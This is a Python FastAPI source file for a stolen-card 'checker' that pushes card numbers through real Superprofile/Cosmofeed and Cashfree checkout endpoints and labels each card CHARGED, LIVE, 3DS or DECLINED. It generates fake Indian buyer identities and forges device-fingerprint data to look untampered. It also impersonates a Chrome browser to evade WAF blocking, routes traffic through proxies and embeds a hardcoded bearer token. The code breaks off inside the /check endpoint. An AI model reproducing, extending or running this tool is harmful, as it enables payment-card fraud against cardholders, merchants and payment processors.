#!/usr/bin/env python3
"""
api.py — Superprofile (Cosmofeed) -> Cashfree checker API.
curl_cffi with chrome150 impersonation + default_headers to avoid WAF 403s.

Modes:
  integratedGroup (default) — Dr Gold Forex Signals
  page                      — LaunchProfitZ / generic page product

Status meanings:
  CHARGED  — payment success
  LIVE     — card valid, bank/funds issue (insufficient, bank_processing_failure)
  3DS      — card live, OTP/2FA required
  DECLINED — card declined (card_number_invalid, risk/fraud, unable to process, etc.)
  CONFIG   — merchant-side issue (payment_method_unsupported)
  ERROR    — only genuine network/server/parse errors

Run:
    pip install curl_cffi --upgrade fastapi uvicorn beautifulsoup4
    python api.py
"""
from __future__ import annotations

import asyncio
import base64
import hashlib
import json
import random
import re
import secrets
import string
import time
import uuid
from datetime import datetime, timezone
from urllib.parse import urlparse, unquote

from curl_cffi import requests as curl_requests
from bs4 import BeautifulSoup
from fastapi import FastAPI, HTTPException, Query
from fastapi.responses import JSONResponse

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# CONSTANTS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
JWT = (
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
    "eyJ1c2VySWQiOiI2YjEzZmY5Y2Q2ZTc2ZDAwMDdhZTIxYmMiLCJpYXQiOjE3OTY0NzI3MzMsImV4cCI6MjExMTgzMjczM30."
    "eul1MYUMKAaWPFugKZmcHYZoPJlKXknpDWdZsBB-TL8"
)

PAYIN_URL     = "https://prod.api.cosmofeed.com/api/muneem/payin"
SESSION_URL   = "https://api.cashfree.com/pg/view/sessions/checkout"
CHECKOUT_BASE = "https://api.cashfree.com/checkout"
PAYMENT_API   = f"{CHECKOUT_BASE}/api/checkouts/payments"
AUTH_URL      = "https://api.cashfree.com/pg/orders-card/authorization"
DIRECT_CHARGE = "https://payments.cashfree.com/pgbillpayuiapi/card/direct-charge"

IMPERSONATE = "chrome150"

UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/150.0.0.0 Mobile Safari/537.36")

RISK_DATA = base64.b64encode(b'{"card_number_input_type":"manual input"}').decode()

app = FastAPI(title="Superprofile Cashfree Checker (curl_cffi)", version="10.0")

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# PRODUCT CONFIGS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
PRODUCT_1 = {
    "mode": "integratedGroup",
    "productId": "6a95128e5853160013932a82",
    "creatorId": "66fcd933f178e60013c06440",
    "planId": "6a95128e5853160013932a83",
    "groupName": "Dr Gold ~ Forex Signals",
    "creatorName": "DR Dhruv",
    "creatorPic": "https://media-cdn.cosmofeed.com/profile/my_image1788154891-2026-31-08-05-41-31.png",
    "groupPic": "https://media-cdn.cosmofeed.com/profile/my_image1788154528-2026-31-08-05-35-28.png",
    "pixelId": "654256330034070",
}

PRODUCT_2 = {
    "mode": "page",
    "productId": "69402cb4a90db60013818838",
    "creatorId": "68a7fd824157d700135cb4b5",
    "subProductId": "69402cb4a90db60013818839",
    "emailFieldId": "48e32ace-acf4-43eb-823f-312b08525a9f",
    "phoneFieldId": "69402cf016a28b00139580ea",
    "amount": 99,
    "minPrice": 299,
    "suggestedPrice": 299,
    "soldQuantity": 1042,
    "referrer": "https://superprofile.bio/vp/launchprofitz---2026-best-earning-system?checkout=true",
}

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# RANDOM CUSTOMER DATA
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
_FIRST = ["Aarav","Rohan","Vikram","Aditya","Karan","Rahul","Arjun","Siddharth",
          "Nikhil","Priya","Neha","Anjali","Kavya","Riya","Ananya","Sneha",
          "Meera","Isha","Dev","Yash","Aryan","Kabir","Ishaan","Tara"]
_LAST  = ["Sharma","Patel","Singh","Kumar","Reddy","Nair","Gupta","Verma",
          "Joshi","Mehta","Shah","Iyer","Rao","Chopra","Malhotra","Bhat",
          "Desai","Kapoor","Sinha","Mishra"]
_CITIES = [
    ("Mumbai","Maharashtra","MH","400001"),
    ("Delhi","Delhi","DL","110001"),
    ("Bangalore","Karnataka","KA","560001"),
    ("Hyderabad","Telangana","TS","500001"),
    ("Chennai","Tamil Nadu","TN","600001"),
    ("Kolkata","West Bengal","WB","700001"),
    ("Pune","Maharashtra","MH","411001"),
    ("Ahmedabad","Gujarat","GJ","380001"),
    ("Jaipur","Rajasthan","RJ","302001"),
    ("Surat","Gujarat","GJ","395001"),
    ("Lucknow","Uttar Pradesh","UP","226001"),
    ("Chandigarh","Punjab","PB","160001"),
    ("Kochi","Kerala","KL","682001"),
    ("Indore","Madhya Pradesh","MP","452001"),
    ("Bhopal","Madhya Pradesh","MP","462001"),
]
_STREETS = ["MG Road","Park Street","Ring Road","Main Road","Lake View",
            "Nehru Nagar","Gandhi Marg","Station Road","Church Street",
            "Brigade Road","Residency Road","Linking Road","FC Road",
            "Anna Salai","Salt Lake"]

def rand_name() -> str:
    return f"{random.choice(_FIRST)} {random.choice(_LAST)}"

def rand_email() -> str:
    f = random.choice(_FIRST).lower(); l = random.choice(_LAST).lower()
    s = random.randint(0, 2)
    if s == 0:   local = f"{f}.{l}{random.randint(1, 999)}"
    elif s == 1: local = f"{f}{l}{random.randint(10, 99)}"
    else:        local = f"{f[0]}.{l}{random.randint(100, 999)}"
    return f"{local}@gmail.com"

def rand_phone() -> str:
    return random.choice("6789") + "".join(random.choices(string.digits, k=9))

def rand_address() -> dict:
    city, state, code, pin = random.choice(_CITIES)
    return {
        "address_line_one": f"{random.randint(1, 999)}, {random.choice(_STREETS)}",
        "city": city, "state": state, "state_code": code,
        "zip_code": pin, "country": "India", "country_code": "IN",
    }

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# HELPERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def gen_ch_token() -> str:
    now = datetime.now(timezone.utc)
    rand = "".join(secrets.choice(string.ascii_uppercase + string.digits) for _ in range(6))
    return f"CH-{now.strftime('%Y%m%d-%H%M%S')}-{rand}"

def gen_device_data(device_id: str, ua: str) -> str:
    payload = {
        "architecture": 127, "audio_fingerprint": 124.08,
        "battery_percentage": "100.00%",
        "browser_anti_fingerprinting_extension": "NA",
        "browser_hash": hashlib.sha256(ua.encode()).hexdigest(),
        "browser_name": "GoogleChrome", "browser_version": "150.0",
        "canvas_device_fingerprint": hashlib.md5(f"{device_id}canvas".encode()).hexdigest(),
        "cookie_enabled": True, "cookie_hash": hashlib.sha256(b"").hexdigest(),
        "device_hash": device_id, "device_type": "Mobile",
        "flash_or_java_detected": False, "high_activity": False,
        "installed_bots": False, "installed_plugins": "NA",
        "internet_type": "mobile", "is_dev_tool_open": False,
        "os_name": "Android", "os_version": "Android 10",
        "privacy_settings": json.dumps({
            "doNotTrack": True, "localStorageDisabled": False,
            "cookiesDisabled": True, "thirdPartyCookiesBlocked": True,
            "fingerprintingResistance": True,
        }),
        "private_browser": False, "private_mode": False,
        "region_language": "en-IN", "region_timezone": "Asia/Calcutta",
        "region_timezone_offset": "+05:30", "sdk_version": 114,
        "screen_height": 788, "screen_width": 360,
        "session_id": hashlib.md5(f"{device_id}session".encode()).hexdigest(),
        "tampering_detection": False, "user_agent": ua,
        "virtual_machine_detection": "NA", "visitor_id": device_id,
        "web_rtc_ips": "NA",
    }
    return base64.b64encode(json.dumps(payload).encode()).decode()

def _parse_proxy(proxy: str | None) -> str | None:
    if not proxy:
        return None
    if "://" not in proxy:
        proxy = "http://" + proxy
    return proxy

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# PAYIN BODY BUILDERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def build_payin_body(amount: float, email: str, phone: str,
                     mode: str = "integratedGroup") -> dict:
    if mode == "page":
        return _build_page_body(amount, email, phone)
    return _build_integrated_group_body(amount, email, phone)

def _build_integrated_group_body(amount: float, email: str, phone: str) -> dict:
    p = PRODUCT_1
    plan = {
        "status": 1, "totalSoldQuantity": 9537, "autopayEnabled": False,
        "_id": p["planId"], "discountedCost": 0, "enableDiscountedPrice": False,
        "days": 36500, "subscriptionPeriod": "VIP Group", "cost": amount,
        "periodQuantity": 1, "planType": "Lifetime",
        "channels": [], "autopayAvailable": False,
    }
    bd = {
        "_id": p["productId"],
        "supportDetails": {"email": "", "phoneNumber": ""},
        "freeTrial": {"days": 0, "status": False},
        "tracking": {
            "facebook": {"pixelId": p["pixelId"],
                         "metrics": ["pageViews", "paymentComplete", "initiatePayment"]},
            "status": True,
        },
        "tandc": {"isEnabled": False},
        "redirectionLink": {"isEnabled": False, "text": None},
        "gstRequired": False, "tradingViewIdRequired": False, "selling": True,
        "telegramUsernameRequired": False, "freeCode": 0, "offerings": [],
        "loginNeeded": True, "groupName": p["groupName"],
        "subscriptionPlans": [plan],
        "creatorId": {
            "_id": p["creatorId"],
            "ProfileSettings": {"ProfilePicture": {}, "DisplayName": p["creatorName"]},
            "verified": False, "defaultCurrency": "INR", "isGlobalCreator": False,
            "certificatesAndLicenses": [],
            "customLogoUrl": p["creatorPic"],
        },
        "genre": "", "groupType": "telegram", "inputFields": [],
        "groupDescription": "<p><br></p>",
        "groupPicture": {"url": p["groupPic"]},
        "searchIndex": {"isIndexable": True}, "creatorCurrency": None,
        "profileData": {
            "_id": "6a17d8b76c593c00134ddd56",
            "profilePicture": p["creatorPic"],
            "displayName": p["creatorName"],
        },
        "isAutopay": False, "isMandate": False,
        "SubscriptionFees": {"amount": amount, "subscriptionPeriodType": "VIP Group",
                              "currency": "INR", "periodQuantity": 1,
                              "planType": "Lifetime", "_id": p["planId"]},
        "selectedPlanId": p["planId"], "couponcode": "", "tradingViewid": "",
        "payoutAmount": amount, "bookingType": "integratedGroup", "planSelected": plan,
        "telegramUsername": "", "paymentProvider": "cashfree",
        "digioDocId": "", "email": email, "phone": phone,
        "queryParams": {"referrer": f"https://superprofile.bio/vig/{p['productId']}",
                        "channelId": p["productId"]},
    }
    return {
        "productId": p["productId"], "creatorId": p["creatorId"],
        "referralCode": "", "discountCode": "", "discountCodeType": None,
        "productType": "integratedGroup", "source": "", "bookingData": bd,
    }

def _build_page_body(amount: float, email: str, phone: str) -> dict:
    """Page-type product — inputFields array + selectedProducts."""
    p = PRODUCT_2
    amount_val = amount if amount else float(p["amount"])
    bd = {
        "inputFields": [
            {
                "_id": p["emailFieldId"],
                "mandatory": True,
                "status": 1,
                "label": "Email",
                "fieldName": "Email",
                "value": email,
                "required": True,
                "fieldType": "email",
                "questionType": "text",
            },
            {
                "_id": p["phoneFieldId"],
                "mandatory": True,
                "status": 1,
                "options": [],
                "immutable": True,
                "isAlwaysVisible": False,
                "isVisible": True,
                "requiresOTP": True,
                "otpEnabled": False,
                "fieldType": "phone",
                "fieldName": "Phone number",
                "value": phone,
                "data": {
                    "dialCode": "91",
                    "name": "India",
                    "countryCode": "in",
                    "format": "+.. .....-.....",
                    "phoneNumber": f"+91{phone}",
                },
                "countryCode": "+91",
                "country": "IN",
                "fieldVerified": False,
                "otpStatus": "",
            },
        ],
        "couponcode": "",
        "bookingType": "page",
        "amountPaid": amount_val,
        "selectedQuantity": 1,
        "gstState": "",
        "gstIn": "",
        "selectedProducts": [
            {
                "lc": None,
                "policies": {
                    "refund": {"raiseRefundRequestDeadline": {"status": False, "durationUnit": "day"}},
                    "fulfilment": {"fulfilmentTimeUnit": "hour"},
                },
                "courseIds": [],
                "images": [],
                "_id": p["subProductId"],
                "productType": 1,
                "priceType": 1,
                "soldQuantity": p["soldQuantity"],
                "link": None,
                "custom": None,
                "availableQuantity": None,
                "price": amount_val,
                "minPrice": p["minPrice"],
                "suggestedPrice": p["suggestedPrice"],
                "quantity": 1,
                "addedToCart": True,
            }
        ],
        "paymentProvider": "cashfree",
        "timeFormat": "HH:mm",
        "timeZone": "Asia/Calcutta",
        "buyerRegion": "bharat",
        "email": email,
        "phone": phone,
        "queryParams": {
            "referrer": p["referrer"],
            "checkout": "true",
        },
    }
    return {
        "productId": p["productId"],
        "creatorId": p["creatorId"],
        "referralCode": "",
        "discountCode": "",
        "discountCodeType": "",
        "productType": "page",
        "bookingData": bd,
        "source": "",
        "oneClickCheckout": False,
    }

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# STEPS 1-4 (curl_cffi sync, default_headers=True for WAF fix)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def _steps_1_4(cc: str, mm: str, yy: str, cvv: str, amount: float,
               mode: str = "integratedGroup",
               proxy: str | None = None) -> dict:
    proxy_url = _parse_proxy(proxy)
    s = curl_requests.Session(impersonate=IMPERSONATE, default_headers=True)
    if proxy_url:
        s.proxies = {"http": proxy_url, "https": proxy_url}

    customer = {
        "name":  rand_name(),
        "email": rand_email(),
        "phone": rand_phone(),
        "addr":  rand_address(),
    }

    try:
        # step 1 — payin (mode-aware)
        body = build_payin_body(amount, customer["email"], customer["phone"], mode)
        r = s.post(PAYIN_URL, json=body, timeout=30, headers={
            "accept": "*/*", "content-type": "application/json",
            "origin": "https://superprofile.bio", "referer": "https://superprofile.bio/",
            "authorization": f"Bearer {JWT}",
            "cosmofeed-request-id": str(uuid.uuid4()), "user-agent": UA,
        })
        data = r.json()
        if not (r.status_code == 200 and data.get("status")):
            return {"error": f"payin: {json.dumps(data)[:300]}"}
        d = data["data"]
        session_id = d["payment_session_id"]

        # step 2 — session loader
        form = {
            "payment_session_id": session_id,
            "x_request_id": "x_request_id_form_atom", "form_id": "form_id_atom",
            "browser_meta": base64.b64encode(json.dumps({"userAgent": UA}).encode()).decode(),
            "platform": "jsxx-p-2026.10.30-x-m-c-156-a-xx.xx",
            "checkForPayFast": "true", "time_spent_on_page": "109172",
        }
        r = s.post(SESSION_URL, data=form, timeout=30, headers={
            "accept": "text/html,application/xhtml+xml,*/*;q=0.8",
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://superprofile.bio", "referer": "https://superprofile.bio/",
            "cookie": f"chx_session_id={session_id}", "user-agent": UA,
        })
        if r.status_code != 200:
            return {"error": f"session: HTTP {r.status_code}"}

        # step 3 — payment method page
        r = s.get(f"{CHECKOUT_BASE}/payment-method/card?pt={session_id}",
                  timeout=30, headers={
                      "accept": "text/html,application/xhtml+xml,*/*;q=0.8",
                      "referer": "https://api.cashfree.com/",
                      "cookie": f"chx_session_id={session_id}",
                      "user-agent": UA,
                  })
        if r.status_code != 200:
            return {"error": f"payment-page: HTTP {r.status_code}"}

        # step 4 — submit card
        device_id = hashlib.md5(f"{session_id}{UA}".encode()).hexdigest()
        a = customer["addr"]
        card = {
            "channel": "post", "card_number": cc,
            "card_holder_name": customer["name"],
            "card_expiry_mm": mm, "card_expiry_yy": yy, "card_cvv": cvv,
            "dcc": False,
            "zip_code": a["zip_code"], "country": a["country"],
            "country_code": a["country_code"],
            "address_line_one": a["address_line_one"],
            "city": a["city"], "state": a["state"], "state_code": a["state_code"],
        }
        payload = {
            "payment_method": {"card": card},
            "save_instrument": False, "risk_data": RISK_DATA, "reward_ids": [],
            "external_screening_token": f"{uuid.uuid4().hex}_{int(datetime.now().timestamp()*1000)}__tt",
            "user_agent": UA,
        }
        r = s.post(PAYMENT_API, json=payload, timeout=60, headers={
            "accept": "*/*", "content-type": "application/json",
            "origin": "https://api.cashfree.com",
            "referer": f"{CHECKOUT_BASE}/payment-method/card?pt={session_id}",
            "x-chxs-id": session_id, "x-client-device": "mobile",
            "x-client-rendering-type": "iframe",
            "x-device-data": gen_device_data(device_id, UA),
            "x-device-id": device_id, "x-request-id": gen_ch_token(),
            "user-agent": UA,
        })

        # Handle 400/422/502 from submit endpoint
        if r.status_code in (400, 422, 502):
            try:
                body = r.json()
            except Exception:
                body = {}
            msg = str(body.get("message") or "")
            code = str(body.get("code") or "")
            low = msg.lower()

            # 3DS / OTP / bank failure — card may be live
            if (
                code == "bank_processing_failure"
                or "otp" in low
                or "2fa" in low
                or "transaction cannot be initiated" in low
            ):
                return {
                    "session_id": session_id,
                    "order_id": d.get("order_id"),
                    "cf_payment_id": None,
                    "three_ds_required": True,
                    "three_ds_message": msg or "Bank processing issue (card may be live)",
                    "raw_code": code,
                    "customer": customer,
                }

            # potential risk / fraud → DECLINED
            if (
                code == "potential_risk_found"
                or "potential risk" in low
                or "fraud" in low
                or "suspicious" in low
                or "risk detected" in low
            ):
                return {
                    "session_id": session_id,
                    "order_id": d.get("order_id"),
                    "cf_payment_id": None,
                    "declined": True,
                    "decline_message": msg or "Transaction declined due to risk",
                    "raw_code": code,
                    "customer": customer,
                }

            # invalid card number → DECLINED
            if (
                code == "card_number_invalid"
                or "invalid card" in low
                or "invalid card number" in low
            ):
                return {
                    "session_id": session_id,
                    "order_id": d.get("order_id"),
                    "cf_payment_id": None,
                    "declined": True,
                    "decline_message": msg or "Invalid card number",
                    "raw_code": code,
                    "customer": customer,
                }

            # unable to process this transaction → DECLINED
            if (
                "unable to process" in low
                or "cannot be processed" in low
                or "cannot process" in low
                or "processing failure" in low
            ):
                return {
                    "session_id": session_id,
                    "order_id": d.get("order_id"),
                    "cf_payment_id": None,
                    "declined": True,
                    "decline_message": msg or "Unable to process transaction",
                    "raw_code": code,
                    "customer": customer,
                }

            # merchant config issue
            if code == "payment_method_unsupported":
                return {
                    "session_id": session_id,
                    "order_id": d.get("order_id"),
                    "merchant_config_error": True,
                    "config_message": msg,
                    "customer": customer,
                }

        if r.status_code != 200:
            return {"error": f"submit: HTTP {r.status_code} {r.text[:300]}"}
        resp = r.json()
        gateway_url = resp.get("data", {}).get("url")
        if not gateway_url:
            return {"error": f"no gateway url: {json.dumps(resp)[:300]}"}

        return {
            "session_id": session_id, "order_id": d.get("order_id"),
            "cf_order_id": d.get("cf_order_id"),
            "cf_payment_id": resp.get("cf_payment_id"),
            "cf_payment_token": resp.get("cf_payment_token"),
            "gateway_url": gateway_url, "action": resp.get("action"),
            "customer": customer,
        }
    finally:
        s.close()

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# 3DS HELPERS
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
_OTP_KEYWORDS = (
    "otp","one time password","one-time password","verification code",
    "security code","sms code","enter code","enter the code","enter otp",
    "challenge code","passcode","verify","authenticate","authentication","3d secure",
)

def _has_otp_field(html: str) -> bool:
    low = html.lower()
    for pat in ('name="otp"',"name='otp'",'id="otp"',"id='otp'",
                'name="challengecode"',"name='challengecode'",
                'name="passcode"',"name='passcode'",
                'name="verificationcode"',"name='verificationcode'",
                'autocomplete="one-time-code"',"autocomplete='one-time-code'",
                'inputmode="numeric"',"inputmode='numeric'"):
        if pat in low: return True
    return any(k in low for k in _OTP_KEYWORDS) and "<input" in low

def _extract_acs_form(html: str) -> dict | None:
    soup = BeautifulSoup(html, "html.parser")
    for form in soup.find_all("form"):
        action = form.get("action") or ""
        if not action: continue
        creq = sess = None
        for inp in form.find_all("input", {"type": "hidden"}):
            n = (inp.get("name") or "").lower()
            if n == "creq": creq = inp.get("value") or ""
            elif n == "threedsessiondata": sess = inp.get("value") or ""
        if creq: return {"action": action, "creq": creq, "session_data": sess or ""}
    return None

def _extract_token_payload(iframe_data: str) -> tuple[bool, dict]:
    if not iframe_data: return False, {}
    try:
        padded = iframe_data + "=" * (-len(iframe_data) % 4)
        decoded = json.loads(base64.b64decode(padded))
    except Exception: return False, {}
    blk = decoded.get("data") or {}
    if blk.get("cardDataType") != "TOKENIZED_CARD": return False, {}
    return True, {
        "tokenCardCryptogram": blk.get("tokenCardCryptogram", ""),
        "tokenCardId": blk.get("tokenCardId", ""),
        "tokenCardExpiryMonth": blk.get("tokenCardExpiryMonth", ""),
        "tokenCardExpiryYear": blk.get("tokenCardExpiryYear", ""),
        "tokenCardIssuer": blk.get("tokenCardIssuer", ""),
    }

def _classify(resp: dict) -> tuple[str, str]:
    if not isinstance(resp, dict): return "ERROR", "bad response"

    code = str(resp.get("code") or "").lower()

    # invalid card number = DECLINED
    if code in ("card_number_invalid", "invalid_card_number",
                "invalid_card", "card_number_error"):
        return "DECLINED", resp.get("message") or "Invalid card number"

    # potential risk / fraud = DECLINED
    if code in ("potential_risk_found", "risk_declined", "fraud_declined"):
        return "DECLINED", resp.get("message") or "Transaction declined due to risk"

    # bank_processing_failure = LIVE
    if code == "bank_processing_failure":
        return "LIVE", resp.get("message") or "Bank processing failure (retry)"

    # payment_method_unsupported = CONFIG
    if code == "payment_method_unsupported":
        return "CONFIG", resp.get("message") or "Payment method not enabled"

    if "error" in resp: return "ERROR", str(resp["error"])

    msg = resp.get("message")
    if isinstance(msg, dict):
        ts = str(msg.get("txnStatus") or "").upper()
        mt = str(msg.get("message") or "").strip()
        low = mt.lower()

        if ts == "SUCCESS": return "CHARGED", mt or "Charged"
        if "insufficient" in low: return "LIVE", mt
        if ("otp" in low or "2fa" in low or "3d" in low
                or "authentication" in low or "challenge" in low):
            return "3DS", mt or "3DS Required"
        if any(k in low for k in ("fraud","risk","suspicious","blocked","security",
                                   "velocity","restricted","compliance")):
            return "DECLINED", mt or "Declined (risk)"
        if "invalid card" in low or "invalid card number" in low:
            return "DECLINED", mt or "Invalid card number"
        if ("unable to process" in low or "cannot be processed" in low
                or "cannot process" in low or "processing failure" in low):
            return "DECLINED", mt or "Unable to process transaction"
        if "declined" in low or ts == "FAILED": return "DECLINED", mt or "Declined"
        return "DECLINED", mt or f"txnStatus={ts}"

    if isinstance(msg, str):
        low = msg.lower()
        if "insufficient" in low: return "LIVE", msg
        if ("otp" in low or "2fa" in low or "3d" in low
                or "authentication" in low or "challenge" in low):
            return "3DS", msg
        if any(k in low for k in ("fraud","risk","suspicious","blocked","security")):
            return "DECLINED", msg
        if "invalid card" in low or "invalid card number" in low:
            return "DECLINED", msg
        if ("unable to process" in low or "cannot be processed" in low
                or "cannot process" in low or "processing failure" in low):
            return "DECLINED", msg
        return "DECLINED", msg

    if str(resp.get("status") or "").upper() == "SUCCESS": return "CHARGED", "Charged"
    return "DECLINED", f"status={resp.get('status')}"

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# STEPS 5-6 (curl_cffi AsyncSession, default_headers=True)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
async def _steps_5_6(ctx: dict, proxy: str | None = None) -> dict:
    proxy_url = _parse_proxy(proxy)
    session = curl_requests.AsyncSession(impersonate=IMPERSONATE, default_headers=True)
    if proxy_url:
        session.proxies = {"http": proxy_url, "https": proxy_url}

    try:
        session.cookies.set("chx_session_id", ctx["session_id"])

        h5 = {
            "accept": "text/html,application/xhtml+xml,*/*;q=0.8",
            "referer": f"{CHECKOUT_BASE}/payment-method/card?pt={ctx['session_id']}",
            "user-agent": UA,
        }
        r = await session.get(ctx["gateway_url"], headers=h5, timeout=30)
        if r.status_code >= 400:
            return {"verdict": "ERROR", "message": f"gateway HTTP {r.status_code}"}
        html = r.text

        soup = BeautifulSoup(html, "html.parser")
        def _val(eid: str) -> str:
            el = soup.find("input", {"id": eid})
            return el["value"] if el and "value" in el.attrs else ""

        acs_form = _extract_acs_form(html)
        if acs_form:
            return await _submit_acs(session, acs_form, "")

        iframe_data = _val("iframeData") or _val("txnData")
        txn_id      = _val("txnID")
        txn_token   = _val("txnToken")
        is_tokenized, _ = _extract_token_payload(iframe_data)

        if not iframe_data or not txn_token:
            return {"verdict": "ERROR", "message": "spinner / no iframe data",
                    "raw": html[:400]}

        # tokenized path
        if is_tokenized:
            auth = await _authorize(session, iframe_data)
            if str(auth.get("status") or "").upper() != "SUCCESS":
                msg = str(auth.get("message") or auth.get("error") or "declined")
                return {"verdict": "DECLINED", "message": f"auth failed: {msg}", "raw": auth}
            am = auth.get("message")
            if isinstance(am, dict) and am.get("transactionId"):
                txn_id = str(am["transactionId"])
            charge = await _direct_charge(session, iframe_data, txn_id, txn_token)
            v, m = _classify(charge)
            return {"verdict": v, "message": m, "raw": charge}

        # plain card path
        auth = await _authorize(session, iframe_data)
        if str(auth.get("status") or "").upper() != "SUCCESS":
            msg = str(auth.get("message") or auth.get("error") or "declined")
            return {"verdict": "DECLINED", "message": f"auth failed: {msg}", "raw": auth}

        am = auth.get("message")
        if isinstance(am, dict):
            creq    = (am.get("data") or {}).get("creq") or ""
            sess    = (am.get("data") or {}).get("threeDSSessionData") or ""
            acs_url = am.get("link") or ""
            if creq and acs_url:
                res = await _submit_acs(
                    session, {"action": acs_url, "creq": creq, "session_data": sess}, sess,
                )
                return {"verdict": res.get("verdict", "DECLINED"),
                        "message": res.get("message", "3DS Required"), "raw": res}
            if am.get("transactionId"):
                txn_id = str(am["transactionId"])

        charge = await _direct_charge(session, iframe_data, txn_id, txn_token)
        v, m = _classify(charge)
        return {"verdict": v, "message": m, "raw": charge}
    finally:
        await session.close()

async def _submit_acs(session, form: dict, hint: str) -> dict:
    acs_url = form["action"]; creq = form["creq"]
    sess_data = form.get("session_data") or hint
    h = {
        "accept": "text/html,application/xhtml+xml,*/*;q=0.8",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://api.cashfree.com",
        "referer": "https://api.cashfree.com/", "user-agent": UA,
    }
    body = {"creq": creq}
    if sess_data: body["threeDSSessionData"] = sess_data
    try:
        r = await session.post(acs_url, data=body, headers=h, timeout=30)
    except Exception:
        return {"verdict": "3DS", "message": "3DS Required (ACS unreachable)"}
    if r.status_code >= 400:
        return {"verdict": "3DS", "message": "3DS Required"}
    if _has_otp_field(r.text):
        return {"verdict": "3DS", "message": "3DS OTP Required"}
    return {"verdict": "3DS", "message": "3DS Required"}

async def _authorize(session, iframe_data: str) -> dict:
    h = {
        "accept": "*/*", "content-type": "application/json",
        "origin": "https://api.cashfree.com",
        "referer": "https://api.cashfree.com/pg/view/gateway/",
        "user-agent": UA,
    }
    try:
        r = await session.post(AUTH_URL, json={"transactionData": iframe_data, "referenceId": ""},
                               headers=h, timeout=30)
        return r.json()
    except Exception as e:
        return {"error": f"auth: {str(e)[:120]}"}

async def _direct_charge(session, iframe_data: str, txn_id: str, txn_token: str) -> dict:
    h = {
        "accept": "*/*", "content-type": "application/json",
        "origin": "https://api.cashfree.com",
        "referer": "https://api.cashfree.com/", "user-agent": UA,
    }
    payload = {
        "transactionToken": txn_token, "transactionId": txn_id,
        "transactionData": iframe_data, "commerceIndicator": "ecom",
    }
    try:
        r = await session.post(DIRECT_CHARGE, json=payload, headers=h, timeout=45)
        return r.json()
    except Exception as e:
        return {"error": f"charge: {str(e)[:120]}"}

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# ORCHESTRATION
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
async def run_check(cc: str, mm: str, yy: str, cvv: str, amount: float,
                    mode: str = "integratedGroup",
                    proxy: str | None = None) -> dict:
    t0 = time.time()
    ctx = await asyncio.to_thread(_steps_1_4, cc, mm, yy, cvv, amount, mode, proxy)

    if "error" in ctx:
        return {"verdict": "ERROR", "message": ctx["error"],
                "elapsed": round(time.time() - t0, 2)}

    if ctx.get("three_ds_required"):
        return {
            "verdict": "3DS",
            "message": ctx.get("three_ds_message", "3DS / Bank verification required"),
            "elapsed": round(time.time() - t0, 2),
            "session_id": ctx["session_id"],
            "order_id": ctx["order_id"],
            "cf_payment_id": None,
            "customer": ctx.get("customer"),
        }

    if ctx.get("declined"):
        return {
            "verdict": "DECLINED",
            "message": ctx.get("decline_message", "Declined"),
            "elapsed": round(time.time() - t0, 2),
            "session_id": ctx["session_id"],
            "order_id": ctx["order_id"],
            "cf_payment_id": None,
            "customer": ctx.get("customer"),
        }

    if ctx.get("merchant_config_error"):
        return {
            "verdict": "CONFIG",
            "message": ctx.get("config_message", "Payment method not enabled"),
            "elapsed": round(time.time() - t0, 2),
            "session_id": ctx["session_id"],
            "order_id": ctx["order_id"],
            "cf_payment_id": None,
            "customer": ctx.get("customer"),
        }

    res = await _steps_5_6(ctx, proxy)
    res["elapsed"]       = round(time.time() - t0, 2)
    res["session_id"]    = ctx["session_id"]
    res["order_id"]      = ctx["order_id"]
    res["cf_payment_id"] = ctx["cf_payment_id"]
    res["customer"]      = ctx.get("customer")
    return res

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# API
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
@app.get("/health")
async def health():
    return {"ok": True, "impersonate": IMPERSONATE, "default_headers": True}

@app.get("/check")
async def check(
    cc: str = Query(..., description="card in cc|mm|yy|cvv format"),
    amount: str = Query("0", description="amount in INR (0 = use product default)"),
    mode: str = Query("integratedGroup", description="integratedGroup or page"),
    proxy: str = Query("", description="optional proxy: user:pass@host:port"),
):
    parts = cc.split("|")
    if len(parts) != 4:
        raise HTTPException(status_code=400, detail="cc must be cc|mm|yy|cvv")
    card_num, mm, yy, cvv = parts
    yy = yy[-2:]
